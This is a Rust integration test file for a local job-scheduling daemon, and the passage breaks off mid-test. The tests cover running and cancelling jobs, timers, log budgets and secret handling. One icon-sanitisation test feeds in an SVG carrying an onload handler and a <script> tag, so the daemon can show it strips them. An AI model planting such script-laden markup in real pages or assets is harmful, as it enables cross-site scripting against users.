//! The daemon as a program: started on a temporary folder, driven through
//! its socket, running real processes.

use std::io::{BufRead, BufReader, Write};
use std::os::unix::net::UnixStream;
use std::path::{Path, PathBuf};
use std::process::{Child, Command};
use std::time::{Duration, Instant};

use serde_json::{Value, json};

struct Daemon {
    child: Child,
    home: tempfile::TempDir,
}

impl Daemon {
    fn start() -> Self {
        Self::start_in(tempfile::tempdir().unwrap())
    }

    fn start_in(home: tempfile::TempDir) -> Self {
        Self::start_with(home, false)
    }

    /// Every connection counts as the menu bar app, so a test can allow a
    /// job to read secrets.
    fn start_trusted() -> Self {
        Self::start_with(tempfile::tempdir().unwrap(), true)
    }

    fn start_with(home: tempfile::TempDir, trust_peers: bool) -> Self {
        Self::start_env(home, trust_peers, &[])
    }

    /// `extra` comes last, so it can replace LOCALCRON_PATH.
    fn start_env(home: tempfile::TempDir, trust_peers: bool, extra: &[(&str, String)]) -> Self {
        let child = Command::new(env!("CARGO_BIN_EXE_localcrond"))
            .env("LOCALCRON_TEST_TRUST_PEERS", if trust_peers { "1" } else { "0" })
            .env("LOCALCRON_HOME", home.path())
            // No ~/.local/bin with a real claude in it.
            .env("HOME", home.path())
            .env("LOCALCRON_PATH", "/usr/bin:/bin")
            .env("SHELL", "/bin/sh")
            // Never the login keychain.
            .env("LOCALCRON_TEST_KEYCHAIN", home.path().join("test.keychain"))
            .envs(extra.iter().map(|(k, v)| (*k, v)))
            .spawn()
            .unwrap();
        let d = Daemon { child, home };
        // Not only the file: bind() makes it before listen() accepts connections.
        wait_for(|| UnixStream::connect(d.socket()).is_ok(), "the socket");
        d
    }

    fn socket(&self) -> PathBuf {
        self.home.path().join("daemon.sock")
    }

    fn dir(&self) -> String {
        self.home.path().to_string_lossy().into_owned()
    }

    fn call(&self, method: &str, params: Value) -> Result<Value, Value> {
        let mut stream = UnixStream::connect(self.socket()).unwrap();
        let line = json!({"id": 1, "method": method, "params": params}).to_string() + "\n";
        stream.write_all(line.as_bytes()).unwrap();
        let mut reply = String::new();
        BufReader::new(stream).read_line(&mut reply).unwrap();
        let reply: Value = serde_json::from_str(&reply).unwrap();
        match reply.get("error") {
            Some(e) => Err(e.clone()),
            None => Ok(reply["result"].clone()),
        }
    }

    fn ok(&self, method: &str, params: Value) -> Value {
        self.call(method, params).unwrap_or_else(|e| panic!("{method}: {e}"))
    }

    fn shell_job(&self, id: &str, command: &str) -> Value {
        json!({"id": id, "schedule": "0 9 * * wed", "kind": "shell", "command": command, "dir": self.dir()})
    }

    fn run(&self, run_id: &str) -> Value {
        let runs = self.ok("list_runs", json!({}));
        runs["runs"].as_array().unwrap().iter().find(|r| r["id"] == run_id).cloned().unwrap()
    }

    fn wait_status(&self, run_id: &str, status: &str) -> Value {
        let mut last = Value::Null;
        wait_for(
            || {
                last = self.run(run_id);
                last["status"] == status
            },
            &format!("run {run_id} to be {status}"),
        );
        last
    }

    /// Kill the daemon with SIGKILL, as a crash would end it.
    fn crash(mut self) -> tempfile::TempDir {
        let _ = self.child.kill();
        let _ = self.child.wait();
        std::mem::replace(&mut self.home, tempfile::tempdir().unwrap())
    }

    fn stop(mut self) -> tempfile::TempDir {
        unsafe { libc_kill(self.child.id() as i32, 15) };
        let _ = self.child.wait();
        std::mem::replace(&mut self.home, tempfile::tempdir().unwrap())
    }
}

impl Drop for Daemon {
    fn drop(&mut self) {
        let _ = self.child.kill();
        let _ = self.child.wait();
    }
}

unsafe extern "C" {
    #[link_name = "kill"]
    fn libc_kill(pid: i32, sig: i32) -> i32;
}

fn wait_for(mut done: impl FnMut() -> bool, what: &str) {
    let start = Instant::now();
    while !done() {
        assert!(start.elapsed() < Duration::from_secs(20), "timed out waiting for {what}");
        std::thread::sleep(Duration::from_millis(50));
    }
}

#[test]
fn a_shell_job_runs_and_its_output_is_kept() {
    let d = Daemon::start();
    let added = d.ok("set_job", json!({"job": d.shell_job("hello", "echo hello from $LOCALCRON_JOB_ID; exit 3")}));
    assert_eq!(added["created"], true);
    assert_eq!(added["job"]["schedule_text"], "At 09:00 on Wednesday");
    assert!(added["job"]["next_run"].as_str().unwrap().contains("T09:00:00"));

    let run = d.ok("run_job", json!({"id": "hello"}))["run"].clone();
    assert_eq!(run["trigger"], "manual");
    let done = d.wait_status(run["id"].as_str().unwrap(), "failed");
    assert_eq!(done["exit_code"], 3);

    let log = d.ok("get_run_log", json!({"run_id": run["id"]}));
    assert!(log["text"].as_str().unwrap().contains("hello from hello"), "{log}");
    let job = d.ok("get_job", json!({"id": "hello"}))["job"].clone();
    assert_eq!(job["last_run"]["exit_code"], 3);
    assert!(job.get("active_run").is_none());
}

#[test]
fn an_existing_id_needs_replace() {
    let d = Daemon::start();
    d.ok("set_job", json!({"job": d.shell_job("a", "true")}));
    let e = d.call("set_job", json!({"job": d.shell_job("a", "false")})).unwrap_err();
    assert_eq!(e["code"], "exists");
    let replaced = d.ok("set_job", json!({"job": d.shell_job("a", "false"), "replace": true}));
    assert_eq!(replaced["created"], false);
    assert_eq!(replaced["job"]["command"], "false");

    let e = d.call("set_job", json!({"job": {"id": "b", "schedule": "0 9 * *", "kind": "shell", "command": "x", "dir": d.dir()}})).unwrap_err();
    assert_eq!(e["code"], "invalid");
    let e = d.call("set_job", json!({"job": d.shell_job("c", "true").as_object().unwrap().clone().into_iter().map(|(k, v)| if k == "dir" { (k, json!("/nope/nowhere")) } else { (k, v) }).collect::<serde_json::Map<_, _>>()})).unwrap_err();
    assert!(e["message"].as_str().unwrap().contains("not a folder"));
    assert_eq!(d.ok("remove_job", json!({"id": "a"}))["removed"], true);
    assert_eq!(d.ok("remove_job", json!({"id": "a"}))["removed"], false);
}

#[test]
fn runs_wait_for_a_free_slot_and_a_busy_job_is_skipped() {
    let d = Daemon::start();
    d.ok("set_config", json!({"max_concurrent": 1}));
    d.ok("set_job", json!({"job": d.shell_job("slow", "sleep 1")}));
    d.ok("set_job", json!({"job": d.shell_job("quick", "echo quick")}));

    let slow = d.ok("run_job", json!({"id": "slow"}))["run"]["id"].as_str().unwrap().to_string();
    d.wait_status(&slow, "running");
    let again = d.ok("run_job", json!({"id": "slow"}))["run"].clone();
    assert_eq!(again["status"], "skipped");
    assert!(again["message"].as_str().unwrap().contains(&slow));

    let quick = d.ok("run_job", json!({"id": "quick"}))["run"]["id"].as_str().unwrap().to_string();
    assert_eq!(d.run(&quick)["status"], "queued");
    assert_eq!(d.ok("status", json!({}))["queued"], 1);
    d.wait_status(&slow, "succeeded");
    d.wait_status(&quick, "succeeded");
}

#[test]
fn cancel_stops_the_whole_process_group() {
    let d = Daemon::start();
    let marker = d.home.path().join("child-alive");
    // The shell starts a child; canceling must stop the child too.
    let command = format!("(sleep 3; touch {}) & wait", marker.display());
    d.ok("set_job", json!({"job": d.shell_job("long", &command)}));
    let run = d.ok("run_job", json!({"id": "long"}))["run"]["id"].as_str().unwrap().to_string();
    wait_for(|| d.run(&run)["pid"].is_number(), "the pid");
    let reply = d.ok("cancel_run", json!({"run_id": run}));
    assert_eq!(reply["canceled"], true);
    let done = d.wait_status(&run, "canceled");
    assert_eq!(done["message"], "canceled");
    std::thread::sleep(Duration::from_millis(3500));
    assert!(!marker.exists(), "the child kept running after cancel");
}

fn pid_alive(pid: i32) -> bool {
    // Signal 0 only checks; a zombie child of no one here is gone soon.
    unsafe { libc_kill(pid, 0) == 0 }
}

/// The pid a job wrote to `name` in its folder.
fn wait_pid_file(d: &Daemon, name: &str) -> i32 {
    let path = d.home.path().join(name);
    let mut pid = 0;
    wait_for(
        || {
            pid = std::fs::read_to_string(&path).ok().and_then(|t| t.trim().parse().ok()).unwrap_or(0);
            pid > 0
        },
        name,
    );
    pid
}

#[test]
fn cancel_stops_a_child_that_left_the_process_group() {
    let d = Daemon::start();
    // perl leaves the group as a daemon does; a group signal misses it.
    let command = "/usr/bin/perl -e 'setpgrp(0, 0); sleep 60' & echo $! > escaped.pid; wait";
    d.ok("set_job", json!({"job": d.shell_job("escape", command)}));
    let run = d.ok("run_job", json!({"id": "escape"}))["run"]["id"].as_str().unwrap().to_string();
    let child = wait_pid_file(&d, "escaped.pid");
    assert!(pid_alive(child));
    d.ok("cancel_run", json!({"run_id": run}));
    d.wait_status(&run, "canceled");
    wait_for(|| !pid_alive(child), "the escaped child to stop");
}

#[test]
fn a_process_still_running_when_the_run_ends_is_stopped_and_named_in_the_log() {
    let d = Daemon::start();
    d.ok("set_job", json!({"job": d.shell_job("leaves", "sleep 60 & echo $! > left.pid; echo done")}));
    let run = d.ok("run_job", json!({"id": "leaves"}))["run"]["id"].as_str().unwrap().to_string();
    let child = wait_pid_file(&d, "left.pid");
    let done = d.wait_status(&run, "succeeded");
    assert_eq!(done["exit_code"], 0);
    assert!(!pid_alive(child), "sleep kept running after its run ended");
    let log = d.ok("get_run_log", json!({"run_id": run}))["text"].as_str().unwrap().to_string();
    assert!(log.contains(&format!("# 1 still running when the run ended, stopped: sleep ({child})")), "{log}");
}

#[test]
fn a_run_records_the_cpu_memory_and_processes_it_used() {
    let d = Daemon::start();
    // About 2.5 s of CPU in a child of the shell, which the shell waits for.
    let busy = "/usr/bin/perl -e '$t = time; 1 while time - $t < 3'";
    d.ok("set_job", json!({"job": d.shell_job("busy", busy)}));
    let run = d.ok("run_job", json!({"id": "busy"}))["run"]["id"].as_str().unwrap().to_string();
    let done = d.wait_status(&run, "succeeded");
    let r = &done["resources"];
    let cpu = r["cpu_secs"].as_f64().unwrap();
    assert!((1.5..10.0).contains(&cpu), "{done}");
    assert!(r["peak_cpu"].as_f64().unwrap() > 50.0, "{done}");
    assert!(r["peak_mem"].as_u64().unwrap() > 100_000, "{done}");
    assert!(r["peak_procs"].as_u64().unwrap() >= 1, "{done}");
    assert!(r["samples"].as_u64().unwrap() >= 1, "{done}");
    let log = d.ok("get_run_log", json!({"run_id": run}))["text"].as_str().unwrap().to_string();
    assert!(log.contains("# resources: CPU "), "{log}");
    let samples = std::fs::read_to_string(d.home.path().join(format!("logs/runs/busy/{run}.metrics"))).unwrap();
    assert!(samples.lines().count() >= 1, "{samples}");

    let m = d.ok("get_run_metrics", json!({"run_id": run}));
    assert_eq!(m["interval_secs"], 2.0);
    assert_eq!(m["run"]["resources"], *r);
    let list = m["samples"].as_array().unwrap();
    assert_eq!(list.len(), samples.lines().count(), "{m}");
    assert!(list.iter().any(|s| s["cpu"].as_f64().unwrap() > 50.0), "{m}");
    let one = d.ok("get_run_metrics", json!({"run_id": run, "max_points": 1}));
    assert_eq!(one["samples"].as_array().unwrap().len(), 1, "{one}");
    assert!(d.call("get_run_metrics", json!({"run_id": "nope.1"})).is_err());
}

#[test]
fn a_run_shorter_than_one_sample_still_has_its_cpu() {
    let d = Daemon::start();
    d.ok("set_job", json!({"job": d.shell_job("quick", "echo hi")}));
    let run = d.ok("run_job", json!({"id": "quick"}))["run"]["id"].as_str().unwrap().to_string();
    let done = d.wait_status(&run, "succeeded");
    assert_eq!(done["resources"]["samples"], 0, "{done}");
    assert!(done["resources"]["cpu_secs"].as_f64().unwrap() >= 0.0, "{done}");
}

#[test]
fn processes_of_a_run_the_daemon_lost_are_stopped_when_it_starts_again() {
    let d = Daemon::start();
    d.ok("set_job", json!({"job": d.shell_job("lost", "echo $$ > lost.pid; sleep 60")}));
    let run = d.ok("run_job", json!({"id": "lost"}))["run"]["id"].as_str().unwrap().to_string();
    let shell = wait_pid_file(&d, "lost.pid");
    wait_for(|| d.run(&run)["pid"].is_number(), "the pid");
    // A crash: no shutdown, the run's processes stay.
    let home = d.crash();
    assert!(pid_alive(shell));
    let d = Daemon::start_in(home);
    assert_eq!(d.run(&run)["status"], "failed");
    wait_for(|| !pid_alive(shell), "the lost run's shell to stop");
}

#[test]
fn force_kills_a_run_that_ignores_sigterm() {
    let d = Daemon::start();
    // An ignored signal stays ignored in the children, so sleep ignores it too.
    d.ok("set_job", json!({"job": d.shell_job("stubborn", "trap '' TERM; sleep 30")}));
    let run = d.ok("run_job", json!({"id": "stubborn"}))["run"]["id"].as_str().unwrap().to_string();
    wait_for(|| d.run(&run)["pid"].is_number(), "the pid");
    assert_eq!(d.ok("cancel_run", json!({"run_id": run}))["canceled"], true);
    std::thread::sleep(Duration::from_millis(500));
    assert_eq!(d.run(&run)["status"], "running", "SIGTERM is ignored, so the run waits for SIGKILL");

    let start = Instant::now();
    let reply = d.ok("cancel_run", json!({"run_id": run, "force": true}));
    assert_eq!(reply["canceled"], true);
    let done = d.wait_status(&run, "canceled");
    assert!(start.elapsed() < Duration::from_secs(5), "force waited for the grace time: {:?}", start.elapsed());
    assert_eq!(done["message"], "killed");
    assert_eq!(d.ok("cancel_run", json!({"run_id": run, "force": true}))["canceled"], false);
}

/// Two jobs due every minute, saved an hour ago: both are caught up at start.
fn write_missed_jobs(home: &Path, command: &str, config: Value) {
    let dir = home.to_string_lossy().into_owned();
    let updated = (chrono::Local::now() - chrono::Duration::hours(1)).fixed_offset().to_rfc3339();
    let job = |id: &str| json!({"id": id, "schedule": "* * * * *", "kind": "shell", "command": command, "dir": dir, "updated_at": updated});
    std::fs::write(home.join("jobs.json"), json!({"version": 1, "jobs": [job("a"), job("b")]}).to_string()).unwrap();
    std::fs::write(home.join("config.json"), config.to_string()).unwrap();
}

#[test]
fn a_paused_daemon_starts_no_scheduled_run_and_resume_does_not_catch_up() {
    let home = tempfile::tempdir().unwrap();
    write_missed_jobs(home.path(), "true", json!({"paused": true}));
    let d = Daemon::start_in(home);
    assert_eq!(d.ok("status", json!({}))["paused"], true);
    std::thread::sleep(Duration::from_millis(500));
    assert_eq!(d.ok("list_runs", json!({}))["runs"], json!([]), "a scheduled run started while paused");

    // A run someone asks for still starts.
    let manual = d.ok("run_job", json!({"id": "a"}))["run"]["id"].as_str().unwrap().to_string();
    d.wait_status(&manual, "succeeded");

    let config = d.ok("set_config", json!({"paused": false}));
    assert_eq!(config["paused"], false);
    assert!(config["resumed_at"].is_string(), "{config}");
    assert_eq!(d.ok("status", json!({}))["paused"], false);
    std::thread::sleep(Duration::from_millis(500));
    let runs = d.ok("list_runs", json!({}))["runs"].as_array().unwrap().clone();
    assert!(runs.iter().all(|r| r["trigger"] != "catch_up"), "a time missed while paused was caught up: {runs:?}");

    // Not after a restart either.
    let d = Daemon::start_in(d.stop());
    std::thread::sleep(Duration::from_millis(500));
    let runs = d.ok("list_runs", json!({}))["runs"].as_array().unwrap().clone();
    assert!(runs.iter().all(|r| r["trigger"] != "catch_up"), "caught up after a restart: {runs:?}");
}

#[test]
fn pausing_cancels_queued_scheduled_runs_and_keeps_the_running_one() {
    let home = tempfile::tempdir().unwrap();
    write_missed_jobs(home.path(), "sleep 2", json!({"max_concurrent": 1}));
    let d = Daemon::start_in(home);
    wait_for(|| d.ok("status", json!({}))["queued"] == 1, "a queued catch-up run");
    let runs = d.ok("list_runs", json!({}))["runs"].as_array().unwrap().clone();
    let id_of = |status: &str| runs.iter().find(|r| r["status"] == status).unwrap()["id"].as_str().unwrap().to_string();
    let (running, queued) = (id_of("running"), id_of("queued"));

    assert_eq!(d.ok("set_config", json!({"paused": true}))["paused"], true);
    let canceled = d.run(&queued);
    assert_eq!(canceled["status"], "canceled");
    assert_eq!(canceled["message"], "LocalCron was paused");
    assert_eq!(d.run(&running)["status"], "running");
    d.wait_status(&running, "succeeded");
}

#[test]
fn a_run_past_its_timeout_is_stopped() {
    let d = Daemon::start();
    let mut job = d.shell_job("stuck", "sleep 30");
    job["timeout_secs"] = json!(1);
    d.ok("set_job", json!({"job": job}));
    let run = d.ok("run_job", json!({"id": "stuck"}))["run"]["id"].as_str().unwrap().to_string();
    let done = d.wait_status(&run, "timed_out");
    assert!(done["ended_at"].is_string());
}

#[test]
fn a_missing_program_fails_with_a_clear_message() {
    let d = Daemon::start();
    d.ok("set_job", json!({"job": {"id": "agent", "schedule": "@daily", "kind": "claude", "prompt": "hi", "dir": d.dir()}}));
    let run = d.ok("run_job", json!({"id": "agent"}))["run"]["id"].as_str().unwrap().to_string();
    let done = d.wait_status(&run, "failed");
    assert!(done["message"].as_str().unwrap().contains("claude was not found in PATH"), "{done}");
}

#[test]
fn a_time_missed_while_stopped_runs_once_at_start() {
    let home = tempfile::tempdir().unwrap();
    let dir = home.path().to_string_lossy().into_owned();
    // Saved an hour ago, due every minute: many times were missed.
    let updated = (chrono::Local::now() - chrono::Duration::hours(1)).fixed_offset().to_rfc3339();
    let jobs = json!({"version": 1, "jobs": [
        {"id": "every-minute", "schedule": "* * * * *", "kind": "shell", "command": "echo caught up", "dir": dir, "updated_at": updated},
        {"id": "no-catch-up", "schedule": "* * * * *", "kind": "shell", "command": "true", "dir": dir, "updated_at": updated, "catch_up": false},
    ]});
    std::fs::write(home.path().join("jobs.json"), jobs.to_string()).unwrap();
    let d = Daemon::start_in(home);
    wait_for(|| d.ok("list_runs", json!({"job_id": "every-minute"}))["runs"].as_array().unwrap().len() == 1, "the catch-up run");
    let runs = d.ok("list_runs", json!({"job_id": "every-minute"}));
    let run = &runs["runs"][0];
    assert_eq!(run["trigger"], "catch_up");
    d.wait_status(run["id"].as_str().unwrap(), "succeeded");
    // Exactly one run, not one per missed minute.
    std::thread::sleep(Duration::from_millis(300));
    let all = d.ok("list_runs", json!({}))["runs"].as_array().unwrap().clone();
    assert!(all.iter().filter(|r| r["job_id"] == "every-minute").count() <= 2, "{all:?}");
    assert!(all.iter().all(|r| r["job_id"] != "no-catch-up" || r["trigger"] != "catch_up"));
}

#[test]
fn jobs_and_runs_survive_a_restart() {
    let d = Daemon::start();
    d.ok("set_job", json!({"job": d.shell_job("keep", "echo kept")}));
    let run = d.ok("run_job", json!({"id": "keep"}))["run"]["id"].as_str().unwrap().to_string();
    d.wait_status(&run, "succeeded");
    d.ok("set_job_enabled", json!({"id": "keep", "enabled": false}));
    let home = d.stop();
    assert!(!Path::new(&home.path().join("daemon.sock")).exists());

    let d = Daemon::start_in(home);
    let job = d.ok("get_job", json!({"id": "keep"}))["job"].clone();
    assert_eq!(job["enabled"], false);
    assert!(job.get("next_run").is_none());
    assert_eq!(job["last_run"]["id"], run.as_str());
}

/// A shell command that prints this many bytes.
fn print_bytes(n: usize) -> String {
    format!("head -c {n} /dev/zero | tr '\\0' a")
}

#[test]
fn the_oldest_logs_go_when_the_logs_use_more_than_the_budget() {
    let d = Daemon::start();
    d.ok("set_config", json!({"log_budget_mb": 1}));
    d.ok("set_job", json!({"job": d.shell_job("many", &print_bytes(400_000))}));
    let mut ids = vec![];
    for _ in 0..4 {
        let id = d.ok("run_job", json!({"id": "many"}))["run"]["id"].as_str().unwrap().to_string();
        let run = d.wait_status(&id, "succeeded");
        assert!(run["log_bytes"].as_u64().unwrap() > 400_000, "{run}");
        ids.push(id);
    }
    // Four logs of 400 KB do not fit in 1 MB; the two newest do.
    let runs = d.ok("list_runs", json!({"job_id": "many"}))["runs"].clone();
    let kept: Vec<&str> = runs.as_array().unwrap().iter().map(|r| r["id"].as_str().unwrap()).collect();
    assert_eq!(kept, [ids[3].as_str(), ids[2].as_str()]);
    // Each run has its log and its samples; both go with the run.
    let mut files: Vec<String> =
        std::fs::read_dir(d.home.path().join("logs/runs/many")).unwrap().map(|e| e.unwrap().file_name().to_string_lossy().into_owned()).collect();
    files.sort();
    let want = |id: &str| [format!("{id}.log"), format!("{id}.metrics")];
    let mut expected: Vec<String> = want(&ids[2]).into_iter().chain(want(&ids[3])).collect();
    expected.sort();
    assert_eq!(files, expected);

    let usage = d.ok("status", json!({}))["logs"].clone();
    assert_eq!(usage["files"], 2, "{usage}");
    assert_eq!(usage["budget_bytes"], 1024 * 1024);
    assert_eq!(usage["largest_job"], "many");
    let bytes = usage["bytes"].as_u64().unwrap();
    assert!((800_000..=1024 * 1024).contains(&bytes), "{usage}");
    assert_eq!(usage["largest_job_bytes"].as_u64().unwrap(), bytes);
}

#[test]
fn the_newest_run_of_each_job_stays_also_over_the_budget() {
    let d = Daemon::start();
    d.ok("set_config", json!({"log_budget_mb": 1}));
    d.ok("set_job", json!({"job": d.shell_job("big", &print_bytes(1_500_000))}));
    let id = d.ok("run_job", json!({"id": "big"}))["run"]["id"].as_str().unwrap().to_string();
    d.wait_status(&id, "succeeded");
    assert_eq!(d.ok("list_runs", json!({"job_id": "big"}))["runs"].as_array().unwrap().len(), 1);

    // A smaller budget deletes at once; the newest run of a job stays.
    d.ok("set_config", json!({"log_budget_mb": 100}));
    d.ok("set_job", json!({"job": d.shell_job("small", "echo hi")}));
    for _ in 0..2 {
        let id = d.ok("run_job", json!({"id": "small"}))["run"]["id"].as_str().unwrap().to_string();
        d.wait_status(&id, "succeeded");
    }
    d.ok("set_config", json!({"log_budget_mb": 1}));
    assert_eq!(d.ok("list_runs", json!({"job_id": "big"}))["runs"].as_array().unwrap().len(), 1);
    assert_eq!(d.ok("list_runs", json!({"job_id": "small"}))["runs"].as_array().unwrap().len(), 1, "the older small run made room");
}

#[test]
fn preview_and_errors() {
    let d = Daemon::start();
    let p = d.ok("preview_schedule", json!({"schedule": "0 9 * * wed", "count": 3}));
    assert_eq!(p["description"], "At 09:00 on Wednesday");
    assert_eq!(p["next"].as_array().unwrap().len(), 3);
    assert_eq!(d.call("preview_schedule", json!({"schedule": "nope"})).unwrap_err()["code"], "invalid");
    assert_eq!(d.call("get_job", json!({"id": "x"})).unwrap_err()["code"], "not_found");
    assert_eq!(d.call("explode", json!({})).unwrap_err()["code"], "unknown_method");
    assert_eq!(d.call("hello", json!({"client": "t", "api_version": "9.0"})).unwrap_err()["code"], "version_mismatch");
    assert_eq!(d.call("set_config", json!({"max_concurrent": 0})).unwrap_err()["code"], "invalid");
}

fn timer(d: &Daemon, id: &str, after: &str, command: &str) -> Value {
    json!({"id": id, "schedule": format!("@in {after}"), "kind": "shell", "command": command, "dir": d.dir()})
}

fn job_exists(d: &Daemon, id: &str) -> bool {
    d.call("get_job", json!({"id": id})).is_ok()
}

#[test]
fn a_timer_runs_once_then_its_job_is_removed_and_its_run_is_kept() {
    let d = Daemon::start();
    let added = d.ok("set_job", json!({"job": timer(&d, "tea", "2s", "echo tea is ready")}))["job"].clone();
    assert!(added["schedule"].as_str().unwrap().starts_with("@at "), "{added}");
    assert!(added["schedule_text"].as_str().unwrap().starts_with("Once, on"), "{added}");
    assert!(added["next_run"].is_string(), "{added}");

    wait_for(|| !job_exists(&d, "tea"), "the timer's job to be removed");
    let runs = d.ok("list_runs", json!({"job_id": "tea"}))["runs"].clone();
    let runs = runs.as_array().unwrap();
    assert_eq!(runs.len(), 1, "{runs:?}");
    assert_eq!(runs[0]["trigger"], "schedule");
    assert_eq!(runs[0]["status"], "succeeded");
    let log = d.ok("get_run_log", json!({"run_id": runs[0]["id"]}));
    assert!(log["text"].as_str().unwrap().contains("tea is ready"), "{log}");

    // The removal is saved: the job does not come back after a restart.
    let d = Daemon::start_in(d.stop());
    assert!(!job_exists(&d, "tea"));
    assert_eq!(d.ok("list_runs", json!({"job_id": "tea"}))["runs"].as_array().unwrap().len(), 1);
}

#[test]
fn a_manual_run_of_a_timer_keeps_the_job() {
    let d = Daemon::start();
    d.ok("set_job", json!({"job": timer(&d, "later", "1h", "true")}));
    let run = d.ok("run_job", json!({"id": "later"}))["run"].clone();
    d.wait_status(run["id"].as_str().unwrap(), "succeeded");
    let job = d.ok("get_job", json!({"id": "later"}))["job"].clone();
    assert_eq!(job["enabled"], true);
    assert!(job["next_run"].is_string(), "{job}");
}

#[test]
fn an_early_run_takes_the_place_of_the_next_scheduled_run() {
    let d = Daemon::start();
    let next = d.ok("set_job", json!({"job": d.shell_job("weekly", "echo early")}))["job"]["next_run"].clone();
    let run = d.ok("run_job", json!({"id": "weekly", "early": true}))["run"].clone();
    assert_eq!(run["trigger"], "early");
    assert_eq!(run["due_at"], next, "{run}");
    d.wait_status(run["id"].as_str().unwrap(), "succeeded");
    let job = d.ok("get_job", json!({"id": "weekly"}))["job"].clone();
    let after = job["next_run"].as_str().unwrap();
    assert!(after > next.as_str().unwrap(), "next_run {after} is not after {next}");

    // Nor when the job is turned off and on, or LocalCron is paused and resumed.
    d.ok("set_job_enabled", json!({"id": "weekly", "enabled": false}));
    assert_eq!(d.ok("set_job_enabled", json!({"id": "weekly", "enabled": true}))["job"]["next_run"], after);
    d.ok("set_config", json!({"paused": true}));
    d.ok("set_config", json!({"paused": false}));
    assert_eq!(d.ok("get_job", json!({"id": "weekly"}))["job"]["next_run"], after);

    // The time it took does not come back after a restart.
    let d = Daemon::start_in(d.stop());
    assert_eq!(d.ok("get_job", json!({"id": "weekly"}))["job"]["next_run"], after);
}

#[test]
fn an_early_run_of_a_busy_job_is_skipped_and_keeps_the_next_run() {
    let d = Daemon::start();
    let next = d.ok("set_job", json!({"job": d.shell_job("busy", "sleep 30")}))["job"]["next_run"].clone();
    let first = d.ok("run_job", json!({"id": "busy"}))["run"]["id"].as_str().unwrap().to_string();
    let early = d.ok("run_job", json!({"id": "busy", "early": true}))["run"].clone();
    assert_eq!(early["status"], "skipped");
    assert!(early.get("due_at").is_none(), "{early}");
    assert_eq!(d.ok("get_job", json!({"id": "busy"}))["job"]["next_run"], next);
    d.ok("cancel_run", json!({"run_id": first, "force": true}));
}

#[test]
fn an_early_run_needs_a_next_run() {
    let d = Daemon::start();
    d.ok("set_job", json!({"job": d.shell_job("off", "true")}));
    d.ok("set_job_enabled", json!({"id": "off", "enabled": false}));
    let e = d.call("run_job", json!({"id": "off", "early": true})).unwrap_err();
    assert_eq!(e["code"], "invalid", "{e}");
    assert_eq!(d.ok("list_runs", json!({"job_id": "off"}))["runs"].as_array().unwrap().len(), 0);
}

#[test]
fn an_early_run_of_a_timer_is_its_one_run() {
    let d = Daemon::start();
    d.ok("set_job", json!({"job": timer(&d, "soon", "1h", "true")}));
    let run = d.ok("run_job", json!({"id": "soon", "early": true}))["run"].clone();
    d.wait_status(run["id"].as_str().unwrap(), "succeeded");
    wait_for(|| !job_exists(&d, "soon"), "the timer's job to be removed");
}

#[test]
fn the_run_of_a_removed_timer_stays_until_the_budget_needs_its_space() {
    let d = Daemon::start();
    d.ok("set_config", json!({"log_budget_mb": 1}));
    d.ok("set_job", json!({"job": timer(&d, "t1", "1s", &print_bytes(700_000))}));
    wait_for(|| !job_exists(&d, "t1"), "the timer's job to be removed");
    assert_eq!(d.ok("list_runs", json!({"job_id": "t1"}))["runs"].as_array().unwrap().len(), 1);

    // Its job is gone, so its newest run is not kept for it.
    d.ok("set_job", json!({"job": d.shell_job("big", &print_bytes(700_000))}));
    let id = d.ok("run_job", json!({"id": "big"}))["run"]["id"].as_str().unwrap().to_string();
    d.wait_status(&id, "succeeded");
    assert_eq!(d.ok("list_runs", json!({"job_id": "t1"}))["runs"].as_array().unwrap().len(), 0);
    assert!(!d.home.path().join("logs/runs/t1").exists());
    assert_eq!(d.ok("list_runs", json!({"job_id": "big"}))["runs"].as_array().unwrap().len(), 1);
}

#[test]
fn a_job_keeps_a_clean_icon_and_a_replace_without_one_keeps_it() {
    let d = Daemon::start();
    let mut job = d.shell_job("flag", "true");
    job["icon"] = json!(r##"<svg viewBox="0 0 16 16" onload="x()"><script>x()</script><path d="M0 0h9" fill="#E5484D"/></svg>"##);
    job["icon_colors"] = json!(true);
    let saved = d.ok("set_job", json!({"job": job}))["job"].clone();
    assert_eq!(saved["icon"], r##"<svg viewBox="0 0 16 16"><path d="M0 0h9" fill="#E5484D"/></svg>"##);
    assert_eq!(saved["icon_colors"], true);

    // An agent that does not know the icon replaces the job: it stays.
    let mut plain = d.shell_job("flag", "echo changed");
    let replaced = d.ok("set_job", json!({"job": plain, "replace": true}))["job"].clone();
    assert_eq!(replaced["icon"], saved["icon"]);
    assert_eq!(replaced["icon_colors"], true);

    // "" removes it.
    plain["icon"] = json!("");
    let removed = d.ok("set_job", json!({"job": plain, "replace": true}))["job"].clone();
    assert!(removed.get("icon").is_none() && removed.get("icon_colors").is_none(), "{removed}");

    let mut bad = d.shell_job("flag", "true");
    bad["icon"] = json!("<html></html>");
    let e = d.call("set_job", json!({"job": bad, "replace": true})).unwrap_err();
    assert!(e["message"].as_str().unwrap().contains("no <svg>"), "{e}");
}

#[test]
fn a_timer_preview_is_one_time_from_now() {
    let d = Daemon::start();
    let p = d.ok("preview_schedule", json!({"schedule": "@in 20m", "count": 3}));
    assert!(p["description"].as_str().unwrap().starts_with("Once, on"), "{p}");
    assert_eq!(p["next"].as_array().unwrap().len(), 1);
    let e = d.call("preview_schedule", json!({"schedule": "@in soon"})).unwrap_err();
    assert!(e["message"].as_str().unwrap().contains("@in 20m"), "{e}");
}

#[test]
fn a_job_gets_its_secret_and_no_reply_or_file_has_the_value() {
    use std::os::unix::fs::PermissionsExt;
    let d = Daemon::start_trusted();
    // The log header shows the command, so it must not spell the value.
    let mut job = d.shell_job("deploy", r#"test "ghp_${GH_TOKEN#ghp_}" = "$GH_TOKEN" && test "${GH_TOKEN#ghp_}" = value1 && echo token-ok"#);
    job["secret_env"] = json!({"GH_TOKEN": "github-token"});

    // Saved, but the reply says what is missing and how to set it.
    let added = d.ok("set_job", json!({"job": job}));
    assert_eq!(
        added["missing_secrets"],
        json!([{"name": "github-token", "env": "GH_TOKEN", "set_command": "localcron secret set github-token"}])
    );
    d.ok("allow_job_secrets", json!({"job": added["job"]}));
    let run = d.ok("run_job", json!({"id": "deploy"}))["run"]["id"].as_str().unwrap().to_string();
    let failed = d.wait_status(&run, "failed");
    assert_eq!(failed["message"], "secret github-token is not set: run localcron secret set github-token in a terminal");

    let set = d.ok(
        "set_secret",
        json!({"name": "github-token", "value": "ghp_value1", "description": "GitHub fine-grained token, repo shop, github.com/settings/tokens"}),
    );
    assert_eq!(set["created"], true);
    assert_eq!(set["secret"]["state"], "ok");
